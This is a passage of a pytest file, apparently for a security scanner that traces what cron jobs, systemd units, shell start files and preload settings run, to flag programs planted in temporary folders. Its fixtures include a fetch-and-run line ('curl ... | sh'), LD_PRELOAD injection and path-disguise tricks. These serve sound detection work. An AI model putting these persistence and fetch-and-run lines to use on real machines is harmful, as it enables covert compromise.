        found = refs.references("atjob", "/var/spool/cron/atjobs/a1", job, ())
        assert any(r.candidates[:1] == ("/opt/bin/planted",) for r in found)

    def test_a_file_that_is_itself_an_entry_judged_by_what_it_runs_is_judged_so_wherever_it_is_read_in(self):
        profile, bashrc = "/root/.profile", "/root/.bashrc"
        outputs = _outputs([("script", profile, ". ~/.bashrc\n"), ("script", bashrc, "/opt/planted/run\n")],
                           {profile: _file("U", 0o644, kind="-"), bashrc: _file("U", 0o644, kind="-"),
                            "/opt/planted/run": _file("U")})  # fmt: skip
        assert _found(outputs) == {("unowned_autorun", "/opt/planted/run")}, "what .bashrc runs, not .bashrc itself"


class TestNinthReview:
    @staticmethod
    def _runs(mechanism: str, path: str, text: str) -> set[str]:
        return {
            c
            for r in refs.references(mechanism, path, text, ())
            if r.how in (refs.RUN, refs.SOURCED)
            for c in r.candidates
        }

    def test_a_config_file_a_shell_reads_in_is_shell_code_judged_by_who_installed_it(self):
        bashrc, conf = "/root/.bashrc", "/etc/apt/apt.conf.d/99x"
        outputs = _outputs([("script", bashrc, f". {conf}\n"), ("apt", conf, "APT::x \"y\";\n")],
                           {bashrc: _file("U", 0o644, kind="-"), conf: _file("U", 0o644, kind="-")})  # fmt: skip
        assert ("unowned_autorun", conf) in _found(outputs)

    def test_a_program_chroot_runs_is_the_one_inside_its_folder(self):
        assert "/var/tmp/r/bin/sh" in self._runs("script", "/etc/init.d/x", "chroot /var/tmp/r /bin/sh\n")
        assert "/bin/sh" not in self._runs("script", "/etc/init.d/x", "chroot /var/tmp/r /bin/sh\n")

    def test_what_bash_itself_runs_from_its_variables_is_read(self):
        runs = self._runs("script", "/root/.bashrc",
                          "PROMPT_COMMAND=/opt/a\nPS1='$(/opt/b)> '\nexport BASH_ENV=/opt/c\n")  # fmt: skip
        assert {"/opt/a", "/opt/b", "/opt/c"} <= runs

    @pytest.mark.parametrize("text", ["x=/opt/a\nread x\n$x\n", "x=/opt/a\nx=$(date)\n$x\n", "x='/opt/a b'\n$x\n",
                                      ". /etc/default/x\n$DAEMON\n", "x=/opt/a\nx+=b\n$x\n"])  # fmt: skip
    def test_a_variable_posture_cannot_be_sure_of_is_said(self, text):
        found = refs.references("script", "/root/.bashrc", text, ())
        assert any(r.how == refs.UNTRACED for r in found)

    def test_a_for_variable_is_sure_inside_its_loop_after_a_sourced_file(self):
        profile = ". /etc/bash.bashrc\nfor i in /etc/profile.d/*.sh; do\n  if [ -r $i ]; then . $i; fi\ndone\n"
        found = refs.references("script", "/etc/profile", profile, ())
        assert not [r for r in found if r.how == refs.UNTRACED and "profile.d" in r.note]

    @pytest.mark.parametrize(("line", "said"), [("ExecReload=/bin/kill -HUP $MAINPID", False),
                                                ("ExecStart=${PROG} --x", True), ("ExecStart=/bin/sh /opt/%i.sh", True)])  # fmt: skip
    def test_systemd_fills_in_what_runs_said_and_a_mere_argument_not(self, line, said):
        found = refs.references("systemd", "/etc/systemd/system/x.service", f"[Service]\n{line}\n", ())
        assert any(r.how == refs.UNTRACED for r in found) == said


class TestTenthReview:
    @staticmethod
    def _refs(mechanism: str, path: str, text: str) -> list:
        return refs.references(mechanism, path, text, ())

    def _runs(self, mechanism: str, path: str, text: str) -> set[str]:
        return {c for r in self._refs(mechanism, path, text) if r.how in (refs.RUN, refs.SOURCED) for c in r.candidates}

    def _said(self, mechanism: str, path: str, text: str) -> bool:
        return any(r.how == refs.UNTRACED for r in self._refs(mechanism, path, text))

    def test_every_value_a_variable_holds_is_followed(self):
        assert {"/var/tmp/x", "/usr/lib/foo/x"} <= self._runs(
            "script", "/root/.bashrc", 'd=/usr/lib/foo; d=/var/tmp\n. "$d/x"\n'
        )

    def test_a_commands_own_path_finds_its_program(self):
        assert "/var/tmp/logger" in self._runs("script", "/etc/init.d/x", "PATH=/var/tmp logger\n")
        assert "/var/tmp/logger" in self._runs("systemd", "/etc/systemd/system/x.service",
                                               "[Service]\nExecStart=/usr/bin/env PATH=/var/tmp logger\n")  # fmt: skip
        assert self._said("script", "/root/.bashrc", "PATH=.:/usr/bin\nlogger\n")
        assert self._said("script", "/root/.bashrc", "read PATH </etc/p\nlogger\n")
        assert self._said("script", "/root/.bashrc", "eval PATH=/tmp\nlogger\n")
        assert not self._said("script", "/root/.bashrc", ". /etc/bash.bashrc\nlogger\n"), (
            "a file read in is judged itself"
        )

    def test_every_folder_a_script_may_be_in_is_followed(self):
        assert {"/a/evil", "/b/evil"} <= self._runs("script", "/etc/init.d/x", "cd /a\n(cd /b)\n./evil\n")
        assert "/var/tmp/evil" in self._runs("script", "/etc/init.d/x", "cd /opt\nenv -C /var/tmp ./evil\n")

    def test_a_path_through_a_processs_own_root_is_the_path(self):
        assert "/var/tmp/evil" in self._runs("script", "/etc/init.d/x", "/proc/self/root/var/tmp/evil\n")
        assert "/var/tmp/evil" in self._runs("script", "/etc/init.d/x", "exec 3</var/tmp/evil\n/dev/fd/3\n")
        assert self._said("script", "/root/.bashrc", "/proc/1/environ\n")

    def test_a_glob_in_a_folders_name_is_said(self):
        assert self._said("cron", "/var/spool/cron/crontabs/root", "* * * * * /[t]mp/evil\n")

    def test_shell_start_files_named_in_cron_and_unit_environments_are_read_in(self):
        crontab = "SHELL=/bin/bash\nBASH_ENV=/var/tmp/x\n* * * * * true\n"
        assert {"/var/tmp/x", "/bin/bash"} <= self._runs("cron", "/var/spool/cron/crontabs/root", crontab)
        assert "/root/.x" in self._runs("cron", "/etc/crontab", "BASH_ENV=.x\n* * * * * root true\n")
        unit = "[Service]\nEnvironment=BASH_ENV=/var/tmp/y\nExecStart=/bin/bash -c true\n"
        assert "/var/tmp/y" in self._runs("systemd", "/etc/systemd/system/x.service", unit)

    @pytest.mark.parametrize("line", ["/usr/bin/env ${PROG}", "/usr/bin/nice $PROG", "/usr/bin/timeout 5 ${PROG}",
                                      "/bin/sh -c %I"])  # fmt: skip
    def test_what_systemd_fills_into_a_launchers_program_is_said(self, line):
        assert self._said("systemd", "/etc/systemd/system/x.service", f"[Service]\nExecStart={line}\n")

    def test_loader_variables_a_command_sets_are_followed(self):
        assert "/var/tmp/x.so" in self._runs("script", "/etc/init.d/x", "d=/var/tmp\nLD_PRELOAD=$d/x.so prog\n")
        assert self._said("script", "/root/.bashrc", "LD_LIBRARY_PATH=. prog\n")


class TestEleventhReview:
    @staticmethod
    def _refs(mechanism: str, path: str, text: str, dirs: tuple[str, ...] = ()) -> list:
        return refs.references(mechanism, path, text, dirs)

    def _runs(self, mechanism: str, path: str, text: str) -> set[str]:
        return {c for r in self._refs(mechanism, path, text) if r.how in (refs.RUN, refs.SOURCED) for c in r.candidates}

    def test_any_number_of_root_prefixes_is_read_without_recursion(self):
        for text in ("/proc/self/root" * 990 + "/var/tmp/x\n", "/proc/1/root" * 80000 + "/var/tmp/x\n"):
            for mechanism, path, entry in (("script", "/etc/init.d/x", text),
                                           ("cron", "/etc/crontab", f"* * * * * root {text}"),
                                           ("systemd", "/etc/systemd/system/x.service",
                                            f"[Service]\nExecStart={text}")):  # fmt: skip
                assert "/var/tmp/x" in self._runs(mechanism, path, entry)
        assert "/var/tmp/x" in self._runs("script", "/etc/init.d/x", "cd /var/tmp\n/proc/self/root/proc/self/cwd/x\n")

    @pytest.mark.parametrize("launcher", ["env", "exec", "nice", "nohup", "timeout 5", "xargs"])
    @pytest.mark.parametrize("name", ["set", "eval", "trap", "export", "times", "exit"])
    def test_a_program_named_like_a_special_builtin_is_found_through_a_launcher(self, launcher, name):
        assert f"/var/tmp/{name}" in {
            c for r in refs.shell(f"{launcher} {name}\n", ("/var/tmp",)) for c in r.candidates
        }, "a launcher execs it from PATH: real bash and dash run that file"

    def test_a_special_builtin_as_the_shells_own_command_word_is_not_looked_up(self):
        for text in ("set -e\n", "export X=1\n", "command eval :\n", "X=1 trap : EXIT\n", "time exit 0\n"):
            assert not [c for r in refs.shell(text, ("/var/tmp",)) for c in r.candidates], text

    def test_shebangs_crons_units_and_the_loader_find_such_names_too(self):
        assert "/usr/bin/set" in self._runs("script", "/etc/init.d/x", "#!/usr/bin/env set\n")
        assert "/usr/bin/eval" in self._runs("cron", "/etc/crontab", "* * * * * root nohup eval\n")
        assert "/usr/bin/trap" in self._runs("systemd", "/etc/systemd/system/x.service",
                                             "[Service]\nExecStart=/usr/bin/env trap\n")  # fmt: skip
        assert any(c.endswith("/exec") for c in self._runs("preload", "/etc/ld.so.preload", "exec\n"))

    def test_loop_variables_and_descriptors_kept_are_bounded(self):
        state = provenance_state.Shell(base=())
        for i in range(provenance_state.MAX_NAMES * 4):
            state.loop(f"a{i}")
        assert len(state.looped) == provenance_state.MAX_NAMES
        text = "exec " + " ".join(f"{i}<<<a" for i in range(3, provenance_state.MAX_FDS * 4)) + "\n"
        command = shell_read.parse(text, True).commands[0]
        state.open_fds(command)
        assert len(state.fds) <= provenance_state.MAX_FDS
        assert len(state.fd_files) <= provenance_state.MAX_FDS

    def test_a_descriptor_past_the_bound_is_said_never_guessed(self):
        many = " ".join(f"{i}<<<a" for i in range(3, provenance_state.MAX_FDS + 10))
        text = f"exec {many} 999<<E\nm1\nE\nsh <&999\n"
        found = refs.shell(text, ("/var/tmp",))
        named = {c for r in found for c in r.candidates}
        assert "/var/tmp/m1" in named or any(r.how == refs.UNTRACED for r in found)

    def test_a_descriptor_reopened_on_a_text_no_longer_names_its_old_file(self):
        named = {c for r in refs.shell("exec 3</var/tmp/a\nexec 3<<<x\n/dev/fd/3\n", ()) for c in r.candidates}
        assert "/var/tmp/a" not in named


class TestTwelfthReview:
    @staticmethod
    def _runs(mechanism: str, path: str, text: str) -> set[str]:
        found = refs.references(mechanism, path, text, ())
        return {c for r in found if r.how in (refs.RUN, refs.SOURCED, refs.READ) for c in r.candidates}

    def test_a_commands_own_redirection_wins_over_an_older_exec(self):
        named = {
            c for r in refs.shell("exec 3</var/tmp/a\nsh /dev/fd/3 3<<E\n/var/tmp/m1\nE\n", ()) for c in r.candidates
        }
        assert "/var/tmp/m1" in named and "/var/tmp/a" not in named

    def test_bash_keeps_a_trap_behind_assignments_command_and_builtin(self):
        for text in ("X=1 trap '/var/tmp/m1' EXIT\n", "command trap '/var/tmp/m1' EXIT\n",
                     "builtin trap '/var/tmp/m1' EXIT\n", "command -p trap '/var/tmp/m1' EXIT\n"):  # fmt: skip
            assert "/var/tmp/m1" in self._runs("script", "/etc/init.d/x", text), text

    def test_launchers_through_command_still_run_their_program(self):
        """The review's case: on RHEL /usr/bin/command is a wrapper (builtin command "$@")."""
        found = refs.references("cron", "/etc/crontab", "* * * * * root env command /var/tmp/evil\n", ())
        assert "/var/tmp/evil" in {c for r in found for c in r.candidates}
        found = refs.references("cron", "/etc/crontab", "* * * * * root nohup command /var/tmp/m1\n", ())
        assert any(r.how == refs.RUN and "/var/tmp/m1" in r.candidates for r in found)

    def test_a_relative_word_through_a_root_prefix_stays_relative(self):
        assert "/var/tmp/x.so" not in self._runs("preload", "/etc/ld.so.preload", "proc/self/root/var/tmp/x.so\n")

    def test_a_processs_own_root_is_understood_by_every_mechanism(self):
        assert "/var/tmp/m1" in self._runs("script", "/etc/init.d/x", "#!/proc/self/root/var/tmp/m1\n")
        assert "/var/tmp/m1.so" in self._runs("preload", "/etc/ld.so.preload", "/proc/self/root/var/tmp/m1.so\n")
        assert "/var/tmp/m1.so" in self._runs(
            "script", "/etc/init.d/x", "LD_PRELOAD=/proc/self/root/var/tmp/m1.so ls\n"
        )
        assert "/var/tmp/m1" in self._runs("systemd", "/etc/systemd/system/x.service",
                                           "[Service]\nExecStart=/proc/1/root/var/tmp/m1\n")  # fmt: skip

    @pytest.mark.parametrize("word", ["eval", "set", "exec", "if", "trap"])
    def test_a_service_executing_a_command_itself_looks_its_first_word_up(self, word):
        for mechanism, path, text in (("systemd", "/etc/systemd/system/x.service", f"[Service]\nExecStart={word} -e\n"),
                                      ("udev", "/etc/udev/rules.d/90-x.rules", f'ACTION=="add", RUN+="{word}"\n'),
                                      ("config", "/etc/xdg/autostart/x.desktop", f"[Desktop Entry]\nExec={word}\n")):  # fmt: skip
            assert any(c.endswith(f"/{word}") for c in self._runs(mechanism, path, text)), (mechanism, word)

    def test_acpid_actions_stay_shell_commands(self):
        assert not any(c.endswith("/eval") for c in self._runs("config", "/etc/acpi/events/x", "action=eval :\n"))

    def test_past_a_launcher_the_shells_own_words_are_programs(self):
        from src.posture.scanners.triage import _program

        assert _program(["env", "exec", "foo"]) == ["exec", "foo"]
        assert _program(["sudo", "-n", "command", "x"]) == ["x"], "RHEL's /usr/bin/command runs its arguments"
        assert _program(["env", "builtin", "foo"]) == ["builtin", "foo"]
        for shell in (["sudo", "-s"], ["sudo", "-i"], ["sudo", "--login"], ["sudo", "-u", "root", "-s"], ["watch"],
                      ["env", "command"], ["nice", "command", "-p"], ["watch", "-n", "5"]):  # fmt: skip
            assert _program([*shell, "exec", "/tmp/x"]) == ["/tmp/x"], f"{shell} hands its words to a shell"
        assert _program(["watch", "-x", "exec", "/tmp/x"]) == ["exec", "/tmp/x"], "watch -x execs them itself"
        for shell in (
            ["sudo", "--sh"],
            ["sudo", "--she"],
            ["sudo", "--shell"],
            ["sudo", "-is"],
            ["sudo", "-Es"],
            ["sudo", "-n", "-s"],
            ["watch", "-n5x"],
            ["watch", "-dx"],
            ["watch", "-tdx"],
            ["watch", "-d", "-n", "5"],
        ):  # fmt: skip (-n5x: -n's value is 5x)
            assert _program([*shell, "exec", "/tmp/x"]) == ["/tmp/x"], shell
        for program in (["sudo", "-uservice"], ["watch", "--exe"], ["watch", "-xn5"], ["env"]):
            assert _program([*program, "exec", "/tmp/x"]) == ["exec", "/tmp/x"], program
        for value_last in (
            ["sudo", "-Eu", "svc"],
            ["sudo", "-nu", "svc"],
            ["watch", "-tn", "5"],
            ["watch", "-tq", "5"],
        ):
            assert _program([*value_last, "/tmp/x"]) == ["/tmp/x"], f"{value_last}: the value is the next word"
        assert _program(["sudo", "-su", "root", "exec", "/tmp/x"]) == ["/tmp/x"], "-s: through a shell"
        assert _program(["watch", "-td", "5", "/tmp/x"]) == ["5", "/tmp/x"], "-d's value is attached only"

        assert _program(["exec", "nice", "foo"]) == ["foo"], "the shell's own exec still launches"
        assert _program(["command", "exec", "foo"]) == ["foo"]
        assert any(
            c.endswith("/exec") for c in {c for r in refs.shell("env exec foo\n", ("/usr/bin",)) for c in r.candidates}
        )

    def test_a_shell_handed_launcher_keeps_the_cron_check_and_the_run_reference(self):
        from src.posture.scanners import triage

        for line in ("sudo -s exec /tmp/x", "sudo --sh exec /tmp/x", "env command exec /tmp/x", "watch exec /tmp/x"):
            assert triage._runs_from_temp(line), line
            found = refs.references("cron", "/etc/crontab", f"* * * * * root {line}\n", ())
            assert any(r.how == refs.RUN and "/tmp/x" in r.candidates for r in found), line


def test_a_huge_exec_line_is_read_in_linear_time():
    """The review of PR #41: shlex took time with the square of one huge word (a desktop Exec= line)."""
    import time

    start = time.process_time()
    refs.references("config", "/etc/xdg/autostart/a.desktop", "[Desktop Entry]\nExec=watch -" + "t" * (1 << 20)
                    + "xn 5 /tmp/x\n", ())  # fmt: skip
    assert time.process_time() - start < 10
    found = refs.references("config", "/etc/xdg/autostart/b.desktop", "[Desktop Entry]\nExec=/opt/v/app --x\n", ())
    assert any("/opt/v/app" in r.candidates for r in found), "an ordinary line is read as before"
    for line in ('Exec="eval" "' + "z" * 9000 + '"', "Exec='exec' '" + "z" * 9000 + "'"):
        found = refs.references("config", "/etc/xdg/autostart/c.desktop", f"[Desktop Entry]\n{line}\n", ())
        assert any(c.endswith(("/eval", "/exec")) for r in found for c in r.candidates), "a quote open at the cut"


class TestLaunchersReadThrough:
    """start-stop-daemon (init scripts), su and runuser, systemd-run and doas: what they run is
    named, and the launcher itself is still looked up."""

    @pytest.mark.parametrize(
        ("line", "runs"),
        [("start-stop-daemon --start --exec /opt/a/x -- -d", "/opt/a/x"), ("start-stop-daemon -S -x /opt/a/x", "/opt/a/x"),
         ("start-stop-daemon --start --startas /opt/a/w --exec /opt/a/x", "/opt/a/w"),
         ("start-stop-daemon --start --exec=/opt/a/x", "/opt/a/x"),
         ("start-stop-daemon --start --exec /usr/bin/python3 -- /opt/a/e.py", "/opt/a/e.py"),
         ("su svc /opt/a/x", "/opt/a/x"), ("su -s /opt/a/sh svc", "/opt/a/sh"), ("su --shell=/opt/a/sh svc", "/opt/a/sh"),
         ("su -c /opt/a/x svc", "/opt/a/x"), ("sudo su - svc -c /opt/a/x", "/opt/a/x"),
         ("runuser -u svc -- /opt/a/x", "/opt/a/x"), ("runuser svc -c /opt/a/x", "/opt/a/x"),
         ("systemd-run --unit=x /opt/a/x", "/opt/a/x"), ("systemd-run -p A=B --uid svc /opt/a/x", "/opt/a/x"),
         ("doas -u svc /opt/a/x", "/opt/a/x")],
    )  # fmt: skip
    def test_what_a_launcher_runs_is_named(self, line, runs):
        found = refs.shell(line + "\n", ("/usr/bin",))
        assert runs in {c for r in found for c in r.candidates}, line

    def test_a_daemon_stopped_runs_nothing_but_the_launcher_is_looked_up(self):
        found = refs.shell("start-stop-daemon --stop --exec /opt/a/x\n", ("/usr/sbin",))
        candidates = {c for r in found for c in r.candidates}
        assert "/opt/a/x" not in candidates and "/usr/sbin/start-stop-daemon" in candidates

    def test_hostile_lines_cost_linear_time(self):
        import time

        for line in ("runuser -u a " * 40_000 + "/x", "start-stop-daemon -" + "S" * 40_000 + "! --exec /x"):
            start = time.process_time()
            refs.shell(line + "\n", ("/usr/bin",))
            assert time.process_time() - start < 10, line[:30]

    def test_main_reading_is_kept_the_launcher_is_still_the_program(self):
        """What these launchers run is added: the launcher itself is still the command's program, so
        the settings judge still sees `su` run, and the launcher is looked up through the command's
        own PATH."""
        from src.posture.scanners.provenance_shell import commands_run

        assert commands_run('su -c "curl -s http://h/x | sh" root\n') == ["su"]
        found = refs.shell("PATH=/opt/bin su - svc -c id\n", ("/usr/bin",))
        assert "/opt/bin/su" in {c for r in found for c in r.candidates}

    def test_after_runuser_u_a_c_is_the_programs_own(self):
        from src.posture.scanners import triage

        found = refs.shell("runuser -u app -- /usr/bin/gunicorn -c /etc/app/gunicorn.conf.py app:app\n", ("/usr/bin",))
        assert "/etc/app/gunicorn.conf.py" not in {c for r in found for c in r.candidates}
        assert not triage._runs_from_temp("runuser -u app -- /usr/bin/app -c /tmp/app.conf")
        assert triage._runs_from_temp("runuser svc -c /tmp/x"), "su-style runuser still takes -c"

    def test_the_cron_temp_check_sees_through_them(self):
        from src.posture.scanners import triage

        for line in ("start-stop-daemon --start --exec /tmp/x", "su svc /tmp/x", "runuser -u svc -- /tmp/x",
                     "systemd-run /tmp/x", "doas /tmp/x", "su -s /usr/bin/fish svc /tmp/x", "doas -nu root /tmp/x",
                     "start-stop-daemon -Sx /tmp/x"):  # fmt: skip
            assert triage._runs_from_temp(line), line
        assert not triage._runs_from_temp("start-stop-daemon --stop --exec /tmp/x")
